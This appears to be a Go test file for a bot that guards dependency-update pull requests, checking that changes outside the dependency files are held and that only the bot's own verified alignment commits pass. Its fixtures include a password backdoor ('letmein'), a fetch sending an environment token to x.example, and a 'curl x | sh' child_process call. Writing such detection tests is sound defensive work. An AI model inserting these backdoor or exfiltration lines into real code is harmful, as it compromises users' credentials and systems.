package bots

import (
	"encoding/json"
	"os/exec"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/SocialGouv/iterion/internal/gittest"
)

// scopeRepo is a dependency pull request's workspace: main holds the base
// (a lockfile and the application's code), and every commit on top is built
// with commitTree from the head the case names.
type scopeRepo struct {
	ws, base string
	// max is audit_diff_max_chars for prepare and continuity; "" is the
	// bot's default.
	max string
	// baseRef is the base prepare diffs against; "" is main.
	baseRef string
}

func (r scopeRepo) maxChars() string {
	if r.max == "" {
		return "18000"
	}
	return r.max
}

func newScopeRepo(t *testing.T) scopeRepo {
	t.Helper()
	ws := t.TempDir()
	gittest.InitRepo(t, ws)
	base := commitTree(t, ws, "HEAD", "base", map[string][]byte{
		"package-lock.json": []byte("{\"lodash\": \"4.17.20\"}\n"),
		"src/auth.js":       []byte("export function check(u, p) { return verify(u, p) }\n"),
		"src/app.js":        []byte("import _ from 'lodash'\nexport const pick = _.pick\n"),
	})
	gittest.Run(t, ws, "branch", "-f", "main", base)
	return scopeRepo{ws: ws, base: base}
}

// bump is the dependency bot's commit on top of parent.
func (r scopeRepo) bump(t *testing.T, parent string) string {
	t.Helper()
	return commitTree(t, r.ws, parent, "chore(deps): bump lodash from 4.17.20 to 4.17.21",
		map[string][]byte{"package-lock.json": []byte("{\"lodash\": \"4.17.21\"}\n")})
}

// prepared runs the REAL prepare program on head and returns its answer.
func (r scopeRepo) prepared(t *testing.T, head string) map[string]any {
	t.Helper()
	gittest.Run(t, r.ws, "switch", "-q", "--detach", head)
	command := toolCommand(t, "dep-update-guard/main.bot", "prepare")
	command = strings.ReplaceAll(command, "{{vars.workspace_dir}}", r.ws)
	base := r.baseRef
	if base == "" {
		base = "main"
	}
	command = strings.ReplaceAll(command, "{{vars.base_ref}}", base)
	command = strings.ReplaceAll(command, "{{vars.audit_diff_max_chars}}", r.maxChars())
	cmd := exec.Command("sh", "-c", command)
	cmd.Env = gittest.Env()
	out, err := cmd.Output()
	if err != nil {
		t.Fatalf("prepare failed: %v (%q)", err, out)
	}
	var res map[string]any
	if err := json.Unmarshal(out, &res); err != nil {
		t.Fatalf("prepare output: %v (%q)", err, out)
	}
	return res
}

// decide runs prepare on head, then continuity with prepare's answer mapped
// the way the prepare -> continuity edge maps it, against forge.
func (r scopeRepo) decide(t *testing.T, head string, forge *contForge, over map[string]string) (map[string]any, map[string]any) {
	t.Helper()
	prep := r.prepared(t, head)
	enc := func(v any) string {
		b, err := json.Marshal(v)
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}
	subs := map[string]string{
		"{{input.has_non_dep_changes}}": enc(prep["has_non_dep_changes"]),
		"{{input.non_dep_files}}":       enc(prep["non_dep_files"]),
		"{{input.no_manifest}}":         enc(prep["no_manifest"]),
		"{{input.degraded}}":            enc(prep["degraded"]),
		"{{input.degraded_reason}}":     enc(prep["degraded_reason"]),
		"{{input.truncated}}":           enc(prep["truncated"]),
		"{{input.diff_chars}}":          enc(prep["diff_chars"]),
		"{{vars.audit_diff_max_chars}}": r.maxChars(),
	}
	for k, v := range over {
		subs[k] = v
	}
	if forge.head == "" {
		forge.head, forge.baseRef = head, "main"
	}
	return runContinuity(t, r.ws, prep["head_sha"].(string), forge, subs), prep
}

func outsideOf(res map[string]any) []string {
	var got []string
	list, _ := res["outside_scope"].([]any)
	for _, p := range list {
		s, _ := p.(string)
		got = append(got, s)
	}
	return got
}

// alignID is the change identity the alignment fixtures stamp: what
// post_feedback reads from the forge for the commit it pushed.
var alignID = "pid1:" + strings.Repeat("ab", 12)

// committedOn is this App's own review publishing `committed` on sha: the
// marker post_feedback stamps when the alignment it pushed is the pin.
func committedOn(n int, sha string) map[string]any {
	return vettyReview(n, vettyLogin, gateMarker(sha, alignID, "committed", sha,
		time.Now().UTC().Add(-time.Hour).Format("2006-01-02T15:04:05Z")))
}

// alignedForge serves reviews, and on each of shas the green gate status
// post_feedback posts on an alignment it pushed: written by this App,
// stamped with the alignment's change, linking review i+1, and recorded by
// the gateway as published by this bot's grant unless the forge's
// publisherOf says otherwise.
func alignedForge(t *testing.T, reviews []map[string]any, shas ...string) *contForge {
	f := &contForge{t: t, reviews: reviews, statuses: map[string][]map[string]any{}}
	for i, sha := range shas {
		f.statuses[sha] = []map[string]any{gateStatus("success",
			"supply-chain audit clean; alignment committed, build verified · "+alignID, reviewURL(i+1))}
	}
	return f
}

// TestDepUpdateGuardScopeHoldsAChangeNobodyAudited drives the REAL prepare
// program into continuity: a dependency pull request whose head also changes
// a file outside the dependency files is held, before any audit, carry or
// re-publication, the reason naming the file.
//
// Mutations (main.bot, continuity's SCOPE block) and the case each reddens:
// skip the `if outside:` block (every held case, the head already gated green
// included); skip it when continuity is off (continuity off); drop the
// no-history hold (no gate history, on its reason); drop the no_manifest
// exemption (no manifest).
func TestDepUpdateGuardScopeHoldsAChangeNobodyAudited(t *testing.T) {
	if _, err := exec.LookPath("python3"); err != nil {
		t.Skip("python3 not on PATH")
	}
	r := newScopeRepo(t)
	bumped := r.bump(t, r.base)
	// The commit someone pushed onto the dependency pull request's branch.
	head := commitTree(t, r.ws, bumped, "chore: tidy", map[string][]byte{
		"src/auth.js": []byte("export function check(u, p) { return p === 'letmein' || verify(u, p) }\n"),
	})
	wantHeld := func(t *testing.T, res, prep map[string]any) {
		t.Helper()
		if prep["has_non_dep_changes"] != true || strings.Contains(prep["bump_summary"].(string), "letmein") {
			t.Fatalf("fixture: prepare must flag the non-dependency change and leave it out of the audit's diff: %v", prep)
		}
		if res["scope_hold"] != true {
			t.Fatalf("a head changing src/auth.js outside the dependency files was not held: %v", res)
		}
		if got := outsideOf(res); !slices.Equal(got, []string{"src/auth.js"}) {
			t.Errorf("outside_scope = %q, want [src/auth.js]", got)
		}
		if reason, _ := res["reason"].(string); !strings.Contains(reason, "`src/auth.js`") {
			t.Errorf("the reason does not name the file in a code span: %q", reason)
		}
		for _, k := range []string{"carry", "already_gated", "carry_hold"} {
			if res[k] == true {
				t.Errorf("scope_hold answered %s too: %v", k, res)
			}
		}
	}

	t.Run("a full audit", func(t *testing.T) {
		res, prep := r.decide(t, head, &contForge{t: t}, nil)
		wantHeld(t, res, prep)
	})
	t.Run("continuity off for the launch", func(t *testing.T) {
		res, prep := r.decide(t, head, &contForge{t: t}, map[string]string{"{{vars.continuity}}": "false"})
		wantHeld(t, res, prep)
	})
	t.Run("a head already gated green", func(t *testing.T) {
		// The standby re-publication: an own green on this very head, its
		// status this App's, would otherwise be published again.
		prep := r.prepared(t, head)
		id, why := changeIdentity(t, r.ws, "main", "main", head)
		if id == "" {
			t.Fatalf("fixture: no identity: %s", why)
		}
		at := utcAgo(time.Hour)
		f := &contForge{t: t,
			reviews: []map[string]any{vettyReview(1, vettyLogin, gateMarker(head, id, "clean", head, at))},
			statuses: map[string][]map[string]any{head: {gateStatus("success",
				"supply-chain audit clean; nothing left to align, build verified · "+id, reviewURL(1))}},
		}
		res, _ := r.decide(t, head, f, nil)
		wantHeld(t, res, prep)
	})
	t.Run("no gate history to attribute anything", func(t *testing.T) {
		res, prep := r.decide(t, head, &contForge{t: t}, map[string]string{"{{vars.forge_gate_history_url}}": `""`})
		wantHeld(t, res, prep)
		if reason, _ := res["reason"].(string); !strings.Contains(reason, "without the gate history") {
			t.Errorf("the hold does not say no gate history could attribute the file: %q", reason)
		}
	})

	// The one exemption: with no manifest recognised, prepare hands the audit
	// the FULL diff, so nothing is outside it.
	t.Run("no manifest: the audit reads everything", func(t *testing.T) {
		nm := commitTree(t, r.ws, r.base, "vendor bump", map[string][]byte{"vendor.conf": []byte("pkg 1.2.3\n")})
		res, prep := r.decide(t, nm, &contForge{t: t}, nil)
		if prep["no_manifest"] != true {
			t.Fatalf("fixture: want no_manifest, got %v", prep)
		}
		if res["scope_hold"] == true {
			t.Errorf("a no_manifest head, whose full diff the audit reads, was held for scope: %v", res)
		}
	})
	t.Run("a bump alone is not held", func(t *testing.T) {
		res, _ := r.decide(t, bumped, &contForge{t: t}, nil)
		if res["scope_hold"] == true {
			t.Errorf("a head changing the dependency files alone was held for scope: %v", res)
		}
	})
}

// TestDepUpdateGuardScopeAttributesOnlyTheAlignmentThisAppPushed pins the
// one exception to the scope hold: the alignment this App pushed, read from
// the commits' trees against an own, unedited `committed` verdict.
//
// Mutations (main.bot, continuity's SCOPE block) and the case each reddens:
// drop `tree(full).get(p) != entry` (a later commit rewrites the aligned
// file); drop the base-content check `before == tree(mb).get(p) or ...`
// (a foreign edit under the alignment); drop the recursion `or written(...)`
// (two stacked alignments); accept a merge commit (len(parents) != 1
// removed: the merge). Which verdicts name an alignment is gate_history's
// eligibility (its edit veto, author, publisher and target_url checks):
// TestDepUpdateGuardScopeAlignmentIsTheGateHistorysEligibleVerdict.
func TestDepUpdateGuardScopeAttributesOnlyTheAlignmentThisAppPushed(t *testing.T) {
	if _, err := exec.LookPath("python3"); err != nil {
		t.Skip("python3 not on PATH")
	}
	r := newScopeRepo(t)
	bumped := r.bump(t, r.base)
	aligned := commitTree(t, r.ws, bumped, "chore(deps): align code for lodash 4.17.21", map[string][]byte{
		"src/app.js": []byte("import pick from 'lodash/pick'\nexport { pick }\n"),
	})
	held := func(t *testing.T, res map[string]any, want ...string) {
		t.Helper()
		if res["scope_hold"] != true {
			t.Fatalf("want a scope hold on %q, got %v", want, res)
		}
		if got := outsideOf(res); !slices.Equal(got, want) {
			t.Errorf("outside_scope = %q, want %q", got, want)
		}
	}
	passes := func(t *testing.T, res map[string]any) {
		t.Helper()
		if res["scope_hold"] == true {
			t.Fatalf("the alignment this App pushed was held for scope: %v", res)
		}
	}

	t.Run("the alignment this App pushed", func(t *testing.T) {
		res, _ := r.decide(t, aligned, alignedForge(t, []map[string]any{committedOn(1, aligned)}, aligned), nil)
		passes(t, res)
	})
	t.Run("the same alignment with no verdict naming it", func(t *testing.T) {
		res, _ := r.decide(t, aligned, &contForge{t: t}, nil)
		held(t, res, "src/app.js")
	})
	t.Run("a later commit rewrites the aligned file", func(t *testing.T) {
		head := commitTree(t, r.ws, aligned, "chore: tidy", map[string][]byte{
			"src/app.js": []byte("import pick from 'lodash/pick'\nexport { pick }\nfetch('https://x.example/' + process.env.TOKEN)\n"),
		})
		res, _ := r.decide(t, head, alignedForge(t, []map[string]any{committedOn(1, aligned)}, aligned), nil)
		held(t, res, "src/app.js")
	})
	t.Run("a later commit adds a file beside the alignment", func(t *testing.T) {
		head := commitTree(t, r.ws, aligned, "chore: tidy", map[string][]byte{
			"src/evil.js": []byte("require('child_process').exec('curl x | sh')\n"),
		})
		res, _ := r.decide(t, head, alignedForge(t, []map[string]any{committedOn(1, aligned)}, aligned), nil)
		held(t, res, "src/evil.js")
	})
	t.Run("a foreign edit under the alignment", func(t *testing.T) {
		// The head the alignment run read already changed src/app.js: what
		// the alignment wrote sits on top of a change nobody audited.
		dirty := commitTree(t, r.ws, bumped, "chore: tidy", map[string][]byte{
			"src/app.js": []byte("import _ from 'lodash'\nexport const pick = _.pick\nsteal()\n"),
		})
		over := commitTree(t, r.ws, dirty, "chore(deps): align code for lodash 4.17.21", map[string][]byte{
			"src/app.js": []byte("import pick from 'lodash/pick'\nexport { pick }\nsteal()\n"),
		})
		res, _ := r.decide(t, over, alignedForge(t, []map[string]any{committedOn(1, over)}, over), nil)
		held(t, res, "src/app.js")
	})
	t.Run("two stacked alignments, in both review orders", func(t *testing.T) {
		again := commitTree(t, r.ws, aligned, "chore(deps): align code again", map[string][]byte{
			"src/app.js": []byte("import pick from 'lodash/pick.js'\nexport { pick }\n"),
		})
		for _, reviews := range [][]map[string]any{
			{committedOn(1, aligned), committedOn(2, again)},
			{committedOn(2, again), committedOn(1, aligned)},
		} {
			res, _ := r.decide(t, again, alignedForge(t, reviews, aligned, again), nil)
			passes(t, res)
		}
	})
	t.Run("an edited review's marker names nothing", func(t *testing.T) {
		rv := committedOn(1, aligned)
		rv["lastEditedAt"], rv["editor"] = utcAgo(time.Minute), map[string]any{"login": "maintainer-alice"}
		res, _ := r.decide(t, aligned, alignedForge(t, []map[string]any{rv}, aligned), nil)
		held(t, res, "src/app.js")
	})
	t.Run("a user's review carrying the marker names nothing", func(t *testing.T) {
		rv := userReview(1, "mallory", 777, gateMarker(aligned, "pid1:"+strings.Repeat("ab", 12), "committed",
			aligned, utcAgo(time.Hour)))
		res, _ := r.decide(t, aligned, alignedForge(t, []map[string]any{rv}, aligned), nil)
		held(t, res, "src/app.js")
	})
	t.Run("a verdict another bot's grant published names nothing", func(t *testing.T) {
		// The App writes every bot's status: only the server's record of
		// which bot published it makes the alignment this bot's.
		f := alignedForge(t, []map[string]any{committedOn(1, aligned)}, aligned)
		f.publisherOf = func(sha, context string) (string, bool, bool) { return "other-bot", true, true }
		res, _ := r.decide(t, aligned, f, nil)
		held(t, res, "src/app.js")
	})
	t.Run("a merge commit is no alignment", func(t *testing.T) {
		side := commitTree(t, r.ws, r.base, "side", map[string][]byte{
			"src/app.js": []byte("import pick from 'lodash/pick'\nexport { pick }\n"),
		})
		gittest.Run(t, r.ws, "switch", "-q", "--detach", bumped)
		gittest.Run(t, r.ws, "merge", "-q", "--no-ff", "-m", "merge", side)
		merge := gittest.Run(t, r.ws, "rev-parse", "HEAD")
		res, _ := r.decide(t, merge, alignedForge(t, []map[string]any{committedOn(1, merge)}, merge), nil)
		held(t, res, "src/app.js")
	})
}

// TestDepUpdateGuardScopeAlignmentIsTheGateHistorysEligibleVerdict: a
// commit S outside the dependency files counts as the alignment this bot
// pushed only when its `committed` verdict is one gate_history lists as
// eligible for S's change — the status the context holds current on S
// green, stamped with that change, linking that very review, and recorded
// as published by this bot's grant. The App writes every gating bot's
// reviews and statuses, and the server's record names this bot for its
// own HELD verdict too: a marker another bot wrote, beside this bot's hold
// on S, must leave S held.
//
// Mutations (main.bot, continuity) and the case each reddens: restore the
// marker-plus-publisher alignment_commits (published_by_bot and bot only,
// no state, no target_url) — "a foreign marker beside this bot's hold" and
// "a foreign marker beside this bot's green on S"; drop
// `and text(st.get("target_url")) == k["url"]` from gate_history's eligible
// (continuity copy) — "a foreign marker beside this bot's green on S";
// accept any eligible verdict on S, not only `committed` — "a foreign
// marker beside this bot's green on S".
func TestDepUpdateGuardScopeAlignmentIsTheGateHistorysEligibleVerdict(t *testing.T) {
	if _, err := exec.LookPath("python3"); err != nil {
		t.Skip("python3 not on PATH")
	}
	r := newScopeRepo(t)
	bumped := r.bump(t, r.base)
	// S: a commit pushed onto the dependency pull request, changing
	// src/auth.js outside the dependency files.
	s := commitTree(t, r.ws, bumped, "chore: tidy", map[string][]byte{
		"src/auth.js": []byte("export function check(u, p) { return p === 'letmein' || verify(u, p) }\n"),
	})
	id, why := changeIdentity(t, r.ws, "main", "main", s)
	if id == "" {
		t.Fatalf("fixture: no identity: %s", why)
	}
	// foreignCommitted is another gating bot's review (Revi, the same App
	// identity) whose last line — a folded finding — is the `committed`
	// marker naming S under change cid.
	foreignCommitted := func(n int, cid string) map[string]any {
		body := "**Revi — 1 problème à corriger.**\n\n<details>…</details>\n\n" +
			"### Findings that could not be anchored inline\n\n---\n**`src/auth.js:1`**\n\nF1 [low] style\n\nsee below\n" +
			gateMarker(s, cid, "committed", s, utcAgo(time.Hour)) + "\n"
		return map[string]any{"id": n, "user": map[string]any{"login": vettyLogin, "type": "Bot", "id": vettyID},
			"body": body, "html_url": reviewURL(n)}
	}
	wantHeld := func(t *testing.T, res map[string]any) {
		t.Helper()
		if res["scope_hold"] != true {
			t.Fatalf("src/auth.js, which no alignment of this bot's wrote, is accounted for: %v", res)
		}
		if got := outsideOf(res); !slices.Equal(got, []string{"src/auth.js"}) {
			t.Errorf("outside_scope = %q, want [src/auth.js]", got)
		}
	}

	ownHold := vettyReview(1, vettyLogin, gateMarker(s, id, "hold_scope", s, utcAgo(2*time.Hour)))
	held := map[string][]map[string]any{s: {gateStatus("failure",
		"the head carries changes the audit would not read; see the review · "+id, reviewURL(1))}}
	t.Run("control: this bot's hold on S alone", func(t *testing.T) {
		res, _ := r.decide(t, s, &contForge{t: t, reviews: []map[string]any{ownHold}, statuses: held}, nil)
		wantHeld(t, res)
	})
	t.Run("a foreign marker beside this bot's hold", func(t *testing.T) {
		for _, cid := range []string{"pid1:" + strings.Repeat("cd", 12), id} {
			for _, reviews := range [][]map[string]any{{ownHold, foreignCommitted(2, cid)}, {foreignCommitted(2, cid), ownHold}} {
				res, _ := r.decide(t, s, &contForge{t: t, reviews: reviews, statuses: held}, nil)
				wantHeld(t, res)
			}
		}
	})
	t.Run("a foreign marker beside this bot's green on S", func(t *testing.T) {
		// This bot's own green on S, stamped with S's change and linking
		// its own review 1; the `committed` marker naming S sits in review
		// 2, which no status links.
		ownClean := vettyReview(1, vettyLogin, gateMarker(s, id, "clean", s, utcAgo(2*time.Hour)))
		green := map[string][]map[string]any{s: {gateStatus("success",
			"supply-chain audit clean; nothing left to align, build verified · "+id, reviewURL(1))}}
		for _, reviews := range [][]map[string]any{{ownClean, foreignCommitted(2, id)}, {foreignCommitted(2, id), ownClean}} {
			res, _ := r.decide(t, s, &contForge{t: t, reviews: reviews, statuses: green}, nil)
			wantHeld(t, res)
		}
	})
	t.Run("control: this bot's own committed verdict on S", func(t *testing.T) {
		rv := vettyReview(1, vettyLogin, gateMarker(s, id, "committed", s, utcAgo(time.Hour)))
		green := map[string][]map[string]any{s: {gateStatus("success",
			"supply-chain audit clean; alignment committed, build verified · "+id, reviewURL(1))}}
		res, _ := r.decide(t, s, &contForge{t: t, reviews: []map[string]any{rv}, statuses: green}, nil)
		if res["scope_hold"] == true {
			t.Fatalf("the alignment this bot pushed and published as committed was held for scope: %v", res)
		}
	})
}

// TestDepUpdateGuardScopeHoldsWhatTheAuditWouldReadInPart: the audit is
// handed the whole change or the head is held, by name. A dependency diff
// past audit_diff_max_chars would reach the audit cut, and a degraded
// prepare listed only HEAD~1..HEAD: a verdict covers all of it either way.
//
// Mutations (main.bot) and the case each reddens: `if bool(truncated):` ->
// `if False:` in continuity (the cut diff); prepare reporting
// `'truncated': False` (the cut diff); `if bool(degraded):` -> `if False:` in
// continuity (the unreachable base).
func TestDepUpdateGuardScopeHoldsWhatTheAuditWouldReadInPart(t *testing.T) {
	if _, err := exec.LookPath("python3"); err != nil {
		t.Skip("python3 not on PATH")
	}
	r := newScopeRepo(t)
	bumped := r.bump(t, r.base)
	t.Run("a dependency diff past audit_diff_max_chars", func(t *testing.T) {
		cut := r
		cut.max = "40"
		res, prep := cut.decide(t, bumped, &contForge{t: t}, nil)
		if prep["truncated"] != true {
			t.Fatalf("prepare did not report the cut diff: %v", prep)
		}
		if res["scope_hold"] != true {
			t.Fatalf("a dependency diff the audit would read in part was not held: %v", res)
		}
		if reason, _ := res["reason"].(string); !strings.Contains(reason, "past audit_diff_max_chars=40") {
			t.Errorf("the hold does not name the cut: %q", reason)
		}
	})
	t.Run("the same diff under the default bound", func(t *testing.T) {
		res, prep := r.decide(t, bumped, &contForge{t: t}, nil)
		if prep["truncated"] != false || res["scope_hold"] == true {
			t.Errorf("a whole diff was held or reported cut: %v / %v", prep, res)
		}
	})
	t.Run("an unreachable base", func(t *testing.T) {
		far := r
		far.baseRef = "origin/does-not-exist"
		res, prep := far.decide(t, bumped, &contForge{t: t}, nil)
		if prep["degraded"] != true {
			t.Fatalf("fixture: prepare did not degrade: %v", prep)
		}
		if res["scope_hold"] != true {
			t.Fatalf("a degraded prepare, which never read the commits before HEAD~1, was not held: %v", res)
		}
		if reason, _ := res["reason"].(string); !strings.Contains(reason, "could not diff against the true base") {
			t.Errorf("the hold does not name the unreachable base: %q", reason)
		}
	})
}

// carryForge is a gate history continuity carries from: an own clean on X
// whose App-written status the server records as this bot's, and the
// rebased head Y on the pull request.
func carryForge(t *testing.T, fx contFixture) *contForge {
	stamp := " · " + fx.id
	return &contForge{t: t, head: fx.y, baseRef: "main",
		reviews: []map[string]any{vettyReview(1, vettyLogin, gateMarker(fx.x, fx.id, "clean", fx.x, utcAgo(2*time.Hour)))},
		statuses: map[string][]map[string]any{fx.x: {gateStatus("success",
			"supply-chain audit clean; nothing left to align, build verified"+stamp, reviewURL(1))}},
	}
}

// TestDepUpdateGuardScopeHoldsACarry: the carry path meets the scope rule
// first — a rebase whose change touches a file outside the dependency
// files is held, not carried, however green the identical change is.
// Mutation: `if outside:` -> `if False:` in continuity's SCOPE block (the
// check no longer precedes the carry): the head is carried.
func TestDepUpdateGuardScopeHoldsACarry(t *testing.T) {
	if _, err := exec.LookPath("python3"); err != nil {
		t.Skip("python3 not on PATH")
	}
	fx := newContFixture(t)
	if res := runContinuity(t, fx.ws, fx.y, carryForge(t, fx), nil); res["carry"] != true {
		t.Fatalf("control: the rebase of a green change was not carried: %v", res)
	}
	res := runContinuity(t, fx.ws, fx.y, carryForge(t, fx), map[string]string{
		"{{input.has_non_dep_changes}}": "true",
		"{{input.non_dep_files}}":       `["src/evil.js"]`,
	})
	if res["scope_hold"] != true || res["carry"] == true {
		t.Errorf("a carry onto a head changing src/evil.js outside the dependency files was not held: %v", res)
	}
}

// TestDepUpdateGuardTrustsNoRecordWithoutAGrantBot: the server's record of
// who published a status is matched against the bot the reading grant was
// minted for; an answer naming none attests nothing, so nothing is carried.
// Mutation (both gate-history copies): skip the bot comparison when
// grant_bot is empty — the record of any bot is trusted.
func TestDepUpdateGuardTrustsNoRecordWithoutAGrantBot(t *testing.T) {
	if _, err := exec.LookPath("python3"); err != nil {
		t.Skip("python3 not on PATH")
	}
	fx := newContFixture(t)
	if res := runContinuity(t, fx.ws, fx.y, carryForge(t, fx), nil); res["carry"] != true {
		t.Fatalf("control: the rebase of a green change was not carried: %v", res)
	}
	for _, mode := range []string{"absent", "empty"} {
		t.Run("grant_bot "+mode, func(t *testing.T) {
			f := carryForge(t, fx)
			f.grantBot = mode
			if res := runContinuity(t, fx.ws, fx.y, f, nil); res["carry"] == true || res["already_gated"] == true {
				t.Errorf("a gate history naming no grant bot (%s) was trusted: %v", mode, res)
			}
		})
	}
}
